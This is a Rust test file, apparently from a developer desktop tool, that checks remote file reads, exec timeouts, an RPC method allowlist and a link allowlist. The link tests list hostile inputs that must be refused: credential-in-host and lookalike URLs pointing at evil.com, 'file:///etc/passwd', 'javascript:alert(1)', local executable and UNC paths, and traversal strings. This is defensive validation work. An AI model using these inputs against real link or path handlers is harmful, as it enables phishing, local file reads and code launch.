            r"C:\Users\me\a.txt",
            "C:/Users/me/a.txt",
            r"\Users\me\a.txt",
            "relative/a.txt",
            "::",
            "FileSystem::",
            r"FileSystem::C:\a.txt",
            r"C:\a::b\c.txt",
            "/home/me/a b.txt",
        ] {
            assert!(!windows_special_path(path), "{path}");
        }
    }

    #[test]
    fn a_special_path_is_read_by_sh_only_on_a_machine_that_is_not_windows() {
        let path = "//server/share/notes.txt";
        // Not Windows: a `//` path is an ordinary POSIX path, read by sh, the path an argument and not source.
        let mut calls = Vec::new();
        let text = read_remote_with(path, |command, args| {
            calls.push((command.to_owned(), args.to_vec()));
            Ok(if calls.len() == 1 { (0, vec![], vec![]) } else { (0, b"notes".to_vec(), vec![]) })
        });
        assert_eq!(text, Ok(Some("notes".into())));
        assert_eq!(calls.len(), 2);
        assert_eq!(calls[1].0, "sh");
        assert_eq!(calls[1].1[3], path);
        assert_eq!(calls[1].1[4], (crate::mod_files::LIMIT + 1).to_string());
        // But if that sh still asks for PowerShell, the path stays refused.
        for code in [126, 127] {
            let mut replies = [Ok((0, vec![], vec![])), Ok((code, vec![], vec![]))].into_iter();
            let actual = read_remote_with(path, |command, _| {
                assert_eq!(command, "sh", "PowerShell never opens a network path");
                replies.next().expect("unexpected retry")
            });
            assert!(actual.is_err(), "exit {code}");
        }
        // A probe that failed for another reason (the machine is gone) says so.
        let lost = read_remote_with(path, |_, _| Err("connection lost".into()));
        assert_eq!(lost, Err("connection lost".into()));
    }

    #[test]
    fn remote_preview_errors_and_limits_are_not_hidden_by_the_powershell_fallback() {
        let path = r"C:\Users\me\notes.txt";
        // sh failing for another reason is the answer: no PowerShell.
        let mut calls = 0;
        let lost = read_remote_with(path, |command, _| {
            calls += 1;
            assert_eq!(command, "sh");
            Err("connection lost".into())
        });
        assert_eq!((lost, calls), (Err("connection lost".into()), 1));
        // Other exit codes are a miss, not a reason to try PowerShell.
        for code in [1, 2, 125, 128] {
            let mut calls = 0;
            let miss = read_remote_with(path, |_, _| {
                calls += 1;
                Ok((code, b"partial".to_vec(), vec![]))
            });
            assert_eq!((miss, calls), (Ok(None), 1), "exit {code}");
        }
        // PowerShell gets the Windows path; its own failure and its miss come through.
        let mut replies = [Ok((127, vec![], vec![])), Err("cannot start powershell.exe".to_owned())].into_iter();
        let failed = read_remote_with(path, |command, args| {
            if command == "powershell.exe" {
                assert_eq!(args, windows_read_args(path).as_slice());
            }
            replies.next().unwrap()
        });
        assert_eq!(failed, Err("cannot start powershell.exe".into()));
        let mut replies = [Ok((127, vec![], vec![])), Ok((1, vec![], vec![]))].into_iter();
        assert_eq!(read_remote_with(path, |_, _| replies.next().unwrap()), Ok(None));
        // An empty file is text; the limit is a byte, and one over it is refused.
        let limit = crate::mod_files::LIMIT as usize;
        for (len, fits) in [(0, true), (limit, true), (limit + 1, false)] {
            let read = read_remote_with("/home/me/f", |_, _| Ok((0, vec![b'a'; len], vec![])));
            match read {
                Ok(Some(text)) => assert!(fits && text.len() == len, "{len}"),
                other => assert!(!fits && other.is_err(), "{len}: {other:?}"),
            }
        }
    }

    #[test]
    fn an_input_keeps_a_selection_colour_it_was_given() {
        let mut tokens = gpui_base::SemanticThemeTokens::default();
        tokens.colors.selection = gpui::hsla(0.6, 0.5, 0.5, 0.3);
        let own = gpui::hsla(0.3, 0.5, 0.5, 0.5);
        let style = gpui_base::input::InputEditorStyle { selection: own, ..Default::default() }.resolved(&tokens);
        assert_eq!(style.selection, own);
        // Transparent is unset: the theme's selection fills in, even a transparent one.
        let unset = gpui_base::input::InputEditorStyle { selection: gpui::hsla(0.3, 0.5, 0.5, 0.0), ..Default::default() }.resolved(&tokens);
        assert_eq!(unset.selection, tokens.colors.selection);
    }

    #[test]
    fn exec_timeout_defaults_caps_and_rejects_invalid_values() {
        assert_eq!(exec_limit(None).unwrap(), EXEC_LIMIT);
        assert_eq!(exec_limit(Some(&HostObject::new().field("timeout", HostValue::Null).into())).unwrap(), EXEC_LIMIT);
        let options = |ms| HostObject::new().field("timeout", ms).into();
        assert_eq!(exec_limit(Some(&options(1250.0))).unwrap(), Duration::from_millis(1250));
        assert_eq!(exec_limit(Some(&options(900_000.0))).unwrap(), EXEC_MAX);
        for ms in [0.0, -1.0, f64::NAN, f64::INFINITY] {
            assert!(exec_limit(Some(&options(ms))).is_err());
        }
        assert!(exec_limit(Some(&HostObject::new().field("timeout", "30").into())).is_err());
    }

    #[test]
    fn exec_timeout_boundaries_and_non_number_values() {
        let options = |v: HostValue| HostObject::new().field("timeout", v).into();
        assert_eq!(exec_limit(Some(&options(HostValue::Number(500.0)))).unwrap(), Duration::from_millis(500));
        assert_eq!(exec_limit(Some(&options(HostValue::Number(600_000.0)))).unwrap(), EXEC_MAX);
        assert_eq!(exec_limit(Some(&options(HostValue::Number(f64::MAX)))).unwrap(), EXEC_MAX);
        assert!(exec_limit(Some(&options(HostValue::Number(f64::MIN_POSITIVE)))).unwrap() <= Duration::from_millis(1));
        for v in [
            HostValue::Number(-0.0),
            HostValue::Number(f64::NEG_INFINITY),
            HostValue::Number(-600_000.0),
            HostValue::Bool(true),
            HostValue::Str(String::new()),
            HostValue::Array(vec![HostValue::Number(1000.0)]),
            HostValue::Object(vec![("ms".into(), HostValue::Number(1000.0))]),
        ] {
            let error = exec_limit(Some(&options(v.clone()))).unwrap_err();
            assert!(format!("{error:?}").contains("timeout must be a positive number of milliseconds"), "{v:?}: {error:?}");
        }
        // Options that are not an object carry no timeout: the default applies.
        assert_eq!(exec_limit(Some(&HostValue::Number(5.0))).unwrap(), EXEC_LIMIT);
        assert_eq!(exec_limit(Some(&HostObject::new().field("cwd", "/tmp").into())).unwrap(), EXEC_LIMIT);
    }

    #[test]
    fn check_mode_shared_store_stays_in_memory() {
        std::thread::spawn(|| {
            install_check_policy();
            // Asserted before any write: a writable store here would be the person's own file.
            with_shared(|store| {
                assert!(!store.writable);
                assert!(store.values.is_empty());
                assert!(store.writer.is_none());
            });
            with_shared(|store| {
                assert!(store.set("u3-check".into(), json!(1)));
                assert!(!store.set("u3-check".into(), json!(1)));
                assert_eq!(store.values.get("u3-check"), Some(&json!(1)));
                assert!(store.writer.is_none());
            });
            finish_shared();
        })
        .join()
        .unwrap();
    }

    #[cfg(unix)]
    #[test]
    fn exec_uses_the_requested_deadline_and_reports_it() {
        let args = ["-c".into(), "sleep 0.15; printf done".into()];
        let error = run_blocking("sh", &args, None, Duration::from_millis(30)).unwrap_err();
        assert!(error.contains("0.03 s"), "{error}");
        let (code, stdout, _) = run_blocking("sh", &args, None, Duration::from_secs(2)).unwrap();
        assert_eq!((code, stdout.as_str()), (0, "done"));
    }

    #[gpui::test]
    async fn rpc_refuses_unlisted_methods_and_reports_a_missing_core(_cx: &mut gpui::TestAppContext) {
        for method in ["", "machine.remove", "gate.stats ", "core.stop", "telemetry.stats ", "telemetry.reset"] {
            let r = rpc_future(method.into(), Value::Null, None).await.unwrap();
            assert!(matches!(r.get("ok"), Some(HostValue::Bool(false))), "{method}");
            assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if s == "method not allowed"), "{method}");
        }
        for method in RPC_ALLOWED {
            let r = rpc_future(method.into(), Value::Null, None).await.unwrap();
            assert!(matches!(r.get("ok"), Some(HostValue::Bool(false))));
            assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if s == "core not connected"));
        }
    }

    // A connected core that fails every call: a refusal must come before it is asked, so the error is
    // "method not allowed", never the core's own "lost the core".
    #[gpui::test]
    async fn rpc_refuses_case_and_whitespace_variants_and_other_core_methods_without_asking_the_core(_cx: &mut gpui::TestAppContext) {
        let core = crate::core_link::offline();
        let methods = [
            "Machine.List", "MACHINE.LIST", "Gate.Stats", " machine.list", "machine.list\n", "\tgate.stats", "gate.stats\r\n",
            "machine", "gate", "machine.list.", "machine.listx", "machine_list", "machine.list\0",
            "terminal.list", "machine.exec", "doc.get", "machine.add", "machine.remove", "gate.reset", "Telemetry.Stats", "telemetry.stats\n", "telemetry",
        ];
        for method in methods {
            for params in [Value::Null, json!({}), json!({"machine": "remote"})] {
                let r = rpc_future(method.into(), params, Some(core.clone())).await.unwrap();
                assert!(matches!(r.get("ok"), Some(HostValue::Bool(false))), "{method:?}");
                assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if s == "method not allowed"), "{method:?}");
                assert!(r.get("result").is_none(), "{method:?}");
            }
        }
    }

    // An allowed method on a core that fails resolves (never rejects) to the core's error text, with no result.
    #[gpui::test]
    async fn rpc_resolves_an_allowed_method_the_core_fails_to_its_error_text(_cx: &mut gpui::TestAppContext) {
        let core = crate::core_link::offline();
        for method in RPC_ALLOWED {
            for params in [Value::Null, json!({}), json!({"path": "C:\\Users\\me\\proj"}), json!([1, "two"])] {
                let r = rpc_future(method.into(), params.clone(), Some(core.clone())).await.unwrap();
                assert!(matches!(r.get("ok"), Some(HostValue::Bool(false))), "{method} {params}");
                let want = format!("{method}: lost the core");
                assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if *s == want), "{method} {params}: {:?}", r.get("error"));
                assert!(r.get("result").is_none(), "{method} {params}");
            }
        }
    }

    // The person's decisions about held items are made on the settings page only.
    #[gpui::test]
    async fn rpc_takes_the_extension_decisions_from_the_settings_frame_only_and_before_the_core_is_asked(_cx: &mut gpui::TestAppContext) {
        let asked = Arc::new(Mutex::new(Vec::new()));
        let seen = asked.clone();
        let core = crate::core_link::answering(move |method, params| {
            seen.lock().unwrap().push((method.to_owned(), params.clone()));
            Some(Ok(json!({"path": "C:\\Work Files\\blocked.html"})))
        });
        let methods = ["extensions.switch", "extensions.report", "extensions.clean", "extensions.clean_keep", "extensions.allow", "extensions.tools"];
        let params = json!({"folder": "C:\\Work Files", "tools": null});
        for method in methods {
            let r = rpc_from(method.into(), params.clone(), Some(core.clone()), false).await.unwrap();
            assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if s == "method not allowed"), "{method}");
            assert!(matches!(r.get("ok"), Some(HostValue::Bool(false))) && r.get("result").is_none(), "{method}");
        }
        assert!(asked.lock().unwrap().is_empty(), "{asked:?}");
        for method in methods {
            let r = rpc_from(method.into(), params.clone(), Some(core.clone()), true).await.unwrap();
            assert!(matches!(r.get("ok"), Some(HostValue::Bool(true))), "{method}");
            assert_eq!(r.get("result").map(from_host), Some(json!({"path": "C:\\Work Files\\blocked.html"})), "{method}");
            let r = rpc_from(method.into(), Value::Null, None, true).await.unwrap();
            assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if s == "core not connected"), "{method}");
        }
        assert_eq!(*asked.lock().unwrap(), methods.map(|m| (m.to_owned(), params.clone())));
        // The three reading calls are open to both.
        for method in RPC_ALLOWED {
            for settings_frame in [false, true] {
                let r = rpc_from(method.into(), json!({}), Some(core.clone()), settings_frame).await.unwrap();
                assert!(matches!(r.get("ok"), Some(HostValue::Bool(true))), "{method} {settings_frame}");
            }
        }
    }

    // A decision is known to the watch at once, so a core that restarts right after it is not given the old one.
    #[gpui::test]
    async fn rpc_makes_the_watch_look_after_each_decision_that_was_taken(_cx: &mut gpui::TestAppContext) {
        const NAME: &str = "mods::tests::rpc_makes_the_watch_look_after_each_decision_that_was_taken";
        const CHILD: &str = "H0X_ADE_TEST_WATCH_LOOKS";
        // Windows of other tests start a watch of their own.
        if std::env::var_os(CHILD).is_none() {
            let home = std::env::temp_dir().join(format!("h0x-mods-watch-{}", std::process::id()));
            let out = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", NAME, "--nocapture"])
                .env(CHILD, "1").env("H0X_ADE_HOME", &home)
                .output().unwrap();
            let log = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
            assert!(out.status.success() && log.contains("1 passed"), "{log}");
            return;
        }
        let looks = Arc::new(Mutex::new(0));
        let seen = looks.clone();
        let core = crate::core_link::answering(move |method, params| {
            if method == "extensions.watch" {
                *seen.lock().unwrap() += 1;
                return Some(Ok(json!({"seen": "s1"})));
            }
            Some(if params["fails"] == true { Err(json!({"code": -32000, "message": "busy"})) } else { Ok(json!({})) })
        });
        let mut core = Arc::into_inner(core).unwrap();
        core.hello = json!({"methods": ["extensions.watch"]});
        let core = Arc::new(core);
        // Well under the 5 s of its own rhythm.
        let reached = |n: i32| (0..300).any(|_| {
            std::thread::sleep(Duration::from_millis(10));
            *looks.lock().unwrap() >= n
        });
        crate::blocker_watch::start(&core);
        assert!(reached(1), "the first look");
        for (i, method) in ["extensions.switch", "extensions.allow", "extensions.tools", "extensions.clean_keep"].into_iter().enumerate() {
            std::thread::sleep(Duration::from_millis(50));
            rpc_from(method.into(), json!({}), Some(core.clone()), true).await.unwrap();
            assert!(reached(i as i32 + 2), "{method}");
        }
        for (method, params) in [("extensions.switch", json!({"fails": true})), ("extensions.report", json!({})), ("gate.stats", json!({}))] {
            rpc_from(method.into(), params, Some(core.clone()), true).await.unwrap();
            std::thread::sleep(Duration::from_millis(100));
            assert_eq!(*looks.lock().unwrap(), 5, "{method}: nothing was decided");
        }
    }

    #[gpui::test]
    async fn rpc_gives_the_settings_frame_no_other_method_or_spelling(_cx: &mut gpui::TestAppContext) {
        let asked = Arc::new(Mutex::new(Vec::new()));
        let seen = asked.clone();
        let core = crate::core_link::answering(move |method, _| {
            seen.lock().unwrap().push(method.to_owned());
            Some(Ok(Value::Null))
        });
        for method in [
            "", "extensions", "extensions.", "extensions.watch", "extensions.switches", "Extensions.Switch", "extensions.switch ", "extensions.list", "extensions.start", "extensions.block", "extensions.undo", "extensions.stop",
            "Extensions.Allow", "EXTENSIONS.ALLOW", "extensions.Clean", " extensions.allow", "extensions.allow ", "extensions.allow\n", "\textensions.report",
            "extensions.allow\0", "extensions.clean.keep", "extensions.clean-keep", "extensions.cleankeep", "extensions.tool", "extensions.toolsx", "extensions.reports", "extensions_allow",
            "skills.report", "skills.scan", "safe.status", "server.stop", "terminal.list", "machine.remove", "Machine.List", "gate.stats ",
        ] {
            let r = rpc_from(method.into(), json!({}), Some(core.clone()), true).await.unwrap();
            assert!(matches!(r.get("error"), Some(HostValue::Str(s)) if s == "method not allowed"), "{method:?}");
            assert!(matches!(r.get("ok"), Some(HostValue::Bool(false))) && r.get("result").is_none(), "{method:?}");
        }
        assert!(asked.lock().unwrap().is_empty(), "{asked:?}");
    }

    // Through the module each mod really gets. No core is connected here, so a method that is let through says so.
    #[test]
    fn rpc_knows_the_settings_frame_by_its_own_name_only() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            let error = |name: &str, props: Value, method: &str| {
                let host = module(Instance { name: name.into(), props }, 1);
                let mut answer = host.begin("rpc", &HostArguments::new([method.into(), to_host(&json!({}))])).unwrap_or_else(|e| panic!("{}", e.message()));
                let mut cx = std::task::Context::from_waker(std::task::Waker::noop());
                let std::task::Poll::Ready(Ok(said)) = answer.as_mut().poll(&mut cx) else { panic!("{name:?} {method}: no answer") };
                from_host(&said)["error"].as_str().unwrap().to_owned()
            };
            for method in RPC_SETTINGS {
                assert_eq!(error("frame-settings", Value::Null, method), "core not connected", "{method}");
                for name in ["", "test", "settings", "frame-account", "frame-welcome", "workspace-chrome", "frame-settings-x", "frame-settings ", "Frame-Settings", "my-mod/frame-settings", "my-mod\\frame-settings"] {
                    assert_eq!(error(name, Value::Null, method), "method not allowed", "{name:?} {method}");
                }
                assert_eq!(error("my-mod", json!({"name": "frame-settings", "alert": true}), method), "method not allowed", "{method}");
            }
            for method in RPC_ALLOWED {
                for name in ["my-mod", "frame-settings"] {
                    assert_eq!(error(name, Value::Null, method), "core not connected", "{name} {method}");
                }
            }
        })
        .join()
        .unwrap();
    }

    #[cfg(unix)]
    #[gpui::test]
    async fn exec_returns_real_output_and_errors_under_the_test_scheduler(_cx: &mut gpui::TestAppContext) {
        let result = exec_future("sh".into(), vec!["-c".into(), "printf out; printf err >&2; exit 7".into()], None, None, EXEC_LIMIT, false).await.unwrap();
        assert!(matches!(result.get("code"), Some(HostValue::Number(7.0))));
        assert!(matches!(result.get("stdout"), Some(HostValue::Str(s)) if s == "out"));
        assert!(matches!(result.get("stderr"), Some(HostValue::Str(s)) if s == "err"));
        assert!(exec_future("herdr_test_missing_command_638".into(), vec![], None, None, EXEC_LIMIT, false).await.is_err());
        let error = exec_future("sh".into(), vec!["-c".into(), "sleep 0.15; printf late".into()], None, None, Duration::from_millis(30), false).await.unwrap_err();
        assert!(error.to_string().contains("0.03 s"), "{error}");
    }

    // Refused before anything starts, here and for another machine.
    #[gpui::test]
    async fn read_only_exec_refuses_other_programs_and_other_git_commands(_cx: &mut gpui::TestAppContext) {
        let refused: [(&str, &[&str]); 8] = [
            ("sh", &["-c", "exit 0"]),
            ("", &[]),
            ("Git", &["status"]),
            ("git.exe", &["status"]),
            (r"C:\Program Files\Git\cmd\git.exe", &["status"]),
            ("git", &[]),
            ("git", &["commit", "-m", "x"]),
            ("git", &["-C", "/r", "status"]),
        ];
        for (command, args) in refused {
            for on in [None, Some("no-such-machine".to_owned())] {
                let args: Vec<String> = args.iter().map(|a| a.to_string()).collect();
                let error = exec_future(command.into(), args.clone(), None, on.clone(), EXEC_LIMIT, true).await.unwrap_err();
                assert!(error.to_string().contains("readOnly"), "{command:?} {args:?} {on:?}: {error}");
            }
        }
    }

    #[test]
    fn live_reads_ignore_unread_inputs_and_keep_pending_changes() {
        let mut revisions = HashMap::new();
        let mut list = LiveReads::default();
        let mut chrome = LiveReads::default();
        list.record("agents", &revisions);
        chrome.record("layout", &revisions);
        revisions.insert("terminals", 1);
        assert!(!list.changed(&revisions));
        assert!(!chrome.changed(&revisions));
        revisions.insert("agents", 1);
        // A callback reading the new snapshot must not swallow a pending redraw.
        list.record("agents", &revisions);
        assert!(list.changed(&revisions));
        assert!(!chrome.changed(&revisions));
        assert!(!list.changed(&revisions));
        // Dependencies first read by a child or a callback remain subscribed.
        list.record("focused", &revisions);
        revisions.insert("focused", 1);
        assert!(list.changed(&revisions));
    }

    #[test]
    fn equal_snapshots_do_not_refresh_readers() {
        std::thread::spawn(|| {
            let reads = Rc::new(RefCell::new(LiveReads::default()));
            LIVE_READS.with_borrow_mut(|copies| { copies.insert(1, Rc::downgrade(&reads)); });
            read(&reads, "agents", |s| &s.agents);
            assert!(!snapshot_changed(1));
            assert!(!publish_agents(json!([])));
            assert!(!snapshot_changed(1));
            assert!(publish_terminals(json!([{"address":"t1"}])));
            assert!(!snapshot_changed(1));
            assert!(publish_agents(json!([{"address":"t1","status":"working"}])));
            assert!(snapshot_changed(1));
            assert!(!snapshot_changed(1));
            assert!(!publish_agents(json!([{"address":"t1","status":"working"}])));
            assert!(!snapshot_changed(1));
            drop(reads);
            assert!(!snapshot_changed(1));
        }).join().unwrap();
    }

    #[test]
    fn revision_moves_only_when_spaces_panes_machines_or_window_change() {
        std::thread::spawn(|| {
            let start = snapshot_revision();
            assert!(publish_spaces(json!([{"id":"s1"}])));
            let spaces = snapshot_revision();
            assert_ne!(spaces, start);
            assert!(!publish_spaces(json!([{"id":"s1"}])), "equal snapshot");
            assert_eq!(snapshot_revision(), spaces);
            assert!(publish_agents(json!([{"address":"t1"}])));
            assert!(publish_terminals(json!([{"address":"t1"}])));
            assert_eq!(snapshot_revision(), spaces, "agents and terminals are not watched");
            assert!(publish_window(json!({"active":false})));
            let inactive = snapshot_revision();
            assert_ne!(inactive, spaces);
            assert!(publish_window(json!({"active":true})));
            assert_ne!(snapshot_revision(), inactive, "switching back moves it too");
            assert!(publish_panes(json!([{"pane":"p1"}])));
            assert!(publish_machines(json!([{"name":null,"layout":"ready"}])));
            assert_eq!(snapshot_revision(), start + 5.0);
        }).join().unwrap();
    }

    #[test]
    fn revision_starts_at_zero_and_ignores_publishes_equal_to_the_empty_defaults() {
        std::thread::spawn(|| {
            assert_eq!(snapshot_revision(), 0.0);
            assert!(!publish_spaces(json!([])));
            assert!(!publish_panes(json!([])));
            assert!(!publish_machines(json!([])));
            assert!(!publish_window(Value::Null));
            assert_eq!(snapshot_revision(), 0.0);
            assert!(publish_window(json!({"active":true})));
            assert!(publish_window(Value::Null), "a window snapshot going away is a change too");
            assert_eq!(snapshot_revision(), 2.0);
        }).join().unwrap();
    }

    #[test]
    fn revision_counts_changes_in_one_tick_separately_and_a_return_to_an_earlier_snapshot() {
        std::thread::spawn(|| {
            assert!(publish_spaces(json!([{"id":"a"}])));
            let before = snapshot_revision();
            // Two snapshots in the same tick: the sum cannot cancel out, every counter only goes up.
            assert!(publish_spaces(json!([{"id":"a"},{"id":"b"}])));
            assert!(publish_panes(json!([{"pane":"p1"}])));
            assert_eq!(snapshot_revision(), before + 2.0);
            // A -> B -> A between two looks: the old stringify saw nothing, the revision still moves.
            let mid = snapshot_revision();
            assert!(publish_spaces(json!([{"id":"a"}])));
            assert!(publish_spaces(json!([{"id":"a"},{"id":"b"}])));
            assert!(snapshot_revision() > mid);
            // Only `active` was compared before; any other window field now moves it too.
            assert!(publish_window(json!({"active":true,"maximized":false})));
            let window = snapshot_revision();
            assert!(publish_window(json!({"active":true,"maximized":true})));
            assert_ne!(snapshot_revision(), window);
            // The other snapshots do not.
            let still = snapshot_revision();
            assert!(publish_tree(json!({"id":"s1","tabs":[]})));
            assert!(publish_trees(json!([{"id":"s1","tabs":[]}])));
            assert!(publish_focused(json!({"pane":"p1"})));
            assert!(publish_floats(json!({"f":{"edge":"top"}})));
            assert_eq!(snapshot_revision(), still);
        }).join().unwrap();
    }

    #[test]
    fn window_visible_reads_no_dependency_and_only_false_means_hidden() {
        std::thread::spawn(|| {
            assert!(window_visible(), "no window snapshot yet");
            let reads = Rc::new(RefCell::new(LiveReads::default()));
            LIVE_READS.with_borrow_mut(|copies| { copies.insert(1, Rc::downgrade(&reads)); });
            assert!(publish_window(json!({"active":true,"visible":true})));
            assert!(window_visible());
            // Unfocused but still on screen: visible. Minimized: not.
            assert!(publish_window(json!({"active":false,"visible":true})));
            assert!(window_visible());
            assert!(publish_window(json!({"active":false})));
            assert!(window_visible(), "a missing field counts as visible");
            assert!(publish_window(json!({"active":false,"visible":false})));
            assert!(!window_visible());
            // Asking never subscribes the copy: a focus change leaves it alone.
            assert!(!snapshot_changed(1));
            assert!(publish_window(json!({"active":true,"visible":false})));
            assert!(!snapshot_changed(1));
            // Reading window() does subscribe it.
            read(&reads, "window", |s| &s.window);
            assert!(publish_window(json!({"active":false,"visible":false})));
            assert!(snapshot_changed(1));
        }).join().unwrap();
    }

    #[test]
    fn revision_stays_exact_up_to_the_largest_safe_js_integer() {
        std::thread::spawn(|| {
            // JS numbers are f64: the sum must still move by one right below 2^53.
            REVISIONS.with_borrow_mut(|r| {
                r.insert("spaces", (1u64 << 52) - 1);
                r.insert("window", (1u64 << 52) - 2);
            });
            let before = snapshot_revision();
            assert_eq!(before, ((1u64 << 53) - 3) as f64);
            assert!(publish_window(json!({"active":false})));
            assert_eq!(snapshot_revision(), before + 1.0);
            assert!(publish_window(json!({"active":true})));
            assert_eq!(snapshot_revision(), 9_007_199_254_740_991.0, "Number.MAX_SAFE_INTEGER");
        }).join().unwrap();
    }

    #[test]
    fn loading_copies_reclaims_closed_command_channels_without_dispatch() {
        std::thread::spawn(|| {
            let inst = Instance { name: "test".into(), props: Value::Null };
            let live = module(inst.clone(), 1);
            for copy in 2..102 {
                drop(module(inst.clone(), copy));
                COMMANDS.with_borrow(|commands| assert!(commands.len() <= 2));
            }
            drop(live);
            let last = module(inst, 102);
            COMMANDS.with_borrow(|commands| assert_eq!(commands.len(), 1));
            drop(last);
        }).join().unwrap();
    }

    #[test]
    fn allowed_link_accepts_only_the_info_page_addresses() {
        for url in ["https://pavii.tech", "https://www.pavii.tech/products/dev-tools/docs/", "https://buckleson.com", "https://pavii.tech/hyperox/privacy", "https://nodejs.org"] {
            assert!(allowed_link(url), "{url}");
        }
        for url in [
            "",
            " ",
            "http://pavii.tech",
            "http://buckleson.com",
            "http://www.pavii.tech/products/dev-tools/docs/",
            "https://pavii.tech/",
            "https://buckleson.com/",
            "https://www.pavii.tech/products/dev-tools/docs",
            "https://www.pavii.tech/products/dev-tools/docs//",
            "https://www.pavii.tech/products/dev-tools/",
            "https://www.pavii.tech",
            "https://www.buckleson.com",
            "https://pavii.tech:443",
            "HTTPS://pavii.tech",
            "https://PAVII.tech",
            "https://Buckleson.com",
            "https://www.pavii.tech/products/Dev-Tools/docs/",
            " https://pavii.tech",
            "https://pavii.tech ",
            "https://pavii.tech\n",
            "https://pavii.tech\0",
            "\thttps://buckleson.com",
            "https://pavii.tech@evil.com",
            "https://evil.com@pavii.tech",
            "https://user:pass@buckleson.com",
            "https://pavii.tech.evil.com",
            "http://nodejs.org",
            "https://nodejs.org/",
            "https://nodejs.org.evil.com",
            "https://buckleson.com.evil",
            "https://evilpavii.tech",
            "https://pav\u{456}i.tech",
            "https://pavii.tech?x=1",
            "https://pavii.tech#top",
            "https://buckleson.com/?",
            "https://www.pavii.tech/products/dev-tools/docs/#install",
            "https://www.pavii.tech/products/dev-tools/docs/../../../../evil",
            "//pavii.tech",
            "pavii.tech",
            "buckleson.com",
            "file:///etc/passwd",
            "file:///C:/Windows/System32/calc.exe",
            r"C:\Windows\System32\calc.exe",
            r"\\server\share\evil.html",
            "javascript:alert(1)",
            "mailto:team@pavii.tech",
            "https://github.com/hyper-0x/h0x-ADE-Releases",
            "https://github.com/hyper-0x/h0x-ADE-Releases/releases/latest/download/HyperOx-android.apk",
            "https://github.com/hyper-0x/h0x-ADE-Releases/releases/latest/download/HyperOx-android.apk?x=1",
            "http://github.com/hyper-0x/h0x-ADE-Releases/releases/latest/download/HyperOx-android.apk",
            "https://github.com/hyper-0x/h0x-ADE-Releases/releases/latest/download/latest.json",
        ] {
            assert!(!allowed_link(url), "{url:?} must be refused");
        }
    }

    #[test]
    fn allowed_link_accepts_only_the_botfather_link_and_a_bots_pairing_link() {
        let pair = |bot: &str, code: &str| format!("https://t.me/{bot}?start={code}");
        let bot = |n: usize| format!("{}bot", "a".repeat(n - 3));
        let good = "https://t.me/my_test_bot?start=AB12CD";
        for url in [
            "https://t.me/BotFather?text=%2Fnewbot".to_owned(),
            good.to_owned(),
            pair(&bot(5), "A"),
            pair(&bot(32), &"z".repeat(64)),
            pair("My_9BOT", "a-Z_09"),
        ] {
            assert!(allowed_link(&url), "{url:?}");
        }
        for url in [
            pair(&bot(4), "AB12CD"),
            pair(&bot(33), "AB12CD"),
            pair("", "AB12CD"),
            pair("my_test_bot", ""),
            pair("my_test_bot", &"z".repeat(65)),
            pair("BotFather", "AB12CD"),
            pair("my_test_boss", "AB12CD"),
            pair("my-test-bot", "AB12CD"),
            pair("my_t\u{e9}st_bot", "AB12CD"),
            pair("my_test_bot", "AB\u{661}2"),
            pair("my_test_bot", "AB%31"),
            pair("my_test_bot", "AB=CD"),
            pair("evil/my_bot", "AB12CD"),
            pair("..\\my_bot", "AB12CD"),
            format!("{good}&x=1"),
            format!("{good}#x"),
            format!("{good}/"),
            format!("{good} "),
            format!("{good}\n"),
            format!("{good}?start=EF"),
            format!(" {good}"),
            good.replace("https", "http"),
            good.replace("https", "HTTPS"),
            good.replace("t.me", "t.me:443"),
            good.replace("t.me", "T.me"),
            good.replace("t.me", "me@t.me"),
            good.replace("t.me", "t.me.evil.com"),
            good.replace("t.me", "telegram.me"),
            good.replace("?start=", "/?start="),
            good.replace("start", "startgroup"),
            "https://t.me/my_test_bot".to_owned(),
            "https://t.me/BotFather".to_owned(),
            "https://t.me/BotFather?text=/newbot".to_owned(),
            "https://t.me/BotFather?text=%2Fnewbot&x=1".to_owned(),
            "https://t.me/BotFather?text=%2Fnewbot ".to_owned(),
            "https://t.me/botfather?text=%2Fnewbot".to_owned(),
            "tg://resolve?domain=my_test_bot&start=AB12CD".to_owned(),
        ] {
            assert!(!allowed_link(&url), "{url:?} must be refused");
        }
    }

    #[gpui::test]
    async fn a_text_for_the_core_reaches_the_programs_input_and_no_error_names_it(_cx: &mut gpui::TestAppContext) {
        // `sort` is on Windows, macOS and Linux, and prints only what it was given.
        for (stdin, lines) in [(Some("b-second\na-first\n"), vec!["a-first", "b-second"]), (Some(""), vec![]), (None, vec![])] {
            let r = fed_future("sort".into(), Vec::new(), None, None, stdin.map(str::to_owned), EXEC_LIMIT, false).await.unwrap();
            assert_eq!(r.get("stdout").and_then(HostValue::as_str).unwrap().lines().collect::<Vec<_>>(), lines, "{stdin:?}");
        }
        let secret = "123456:SECRET-TOKEN";
        let (program, args) = if cfg!(windows) { ("ping", vec!["-n", "15", "127.0.0.1"]) } else { ("sleep", vec!["15"]) };
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        for (program, args, why) in [(program, args, "took longer than"), ("h0x-no-such-program", Vec::new(), "cannot run")] {
            let e = run_once(program, &args, None, Some(secret), Duration::from_millis(300)).unwrap_err();
            assert!(e.contains(why) && !e.contains("SECRET"), "{e}");
        }
    }

    #[test]
    fn only_core_takes_a_text_and_the_new_telegram_commands_keep_the_sign_in_gate() {
        let line = |name: &str| DECLARATIONS.lines().find(|l| l.starts_with(&format!("export function {name}("))).unwrap();
        assert!(line("core").contains("options?: { stdin?: string }"), "{}", line("core"));
        assert!(!line("exec").contains("stdin"), "{}", line("exec"));
        let v = |s: &str| s.split(' ').map(str::to_owned).collect::<Vec<_>>();
        assert!(pairing_gate(&v("bridge pair --transport telegram --link --json"), false).is_err());
        for free in ["bridge telegram token --check --json", "bridge qr https://t.me/BotFather?text=%2Fnewbot --json", "read h0x-bridge-telegram"] {
            assert!(pairing_gate(&v(free), false).is_ok(), "{free}");
        }
    }

    #[test]
    fn the_settings_page_embeds_no_android_app_qr_or_download_address() {
        assert!(!FRAME_MODS.iter().any(|(p, _)| *p == "settings/android-qr.svg"), "the APK QR is not shipped");
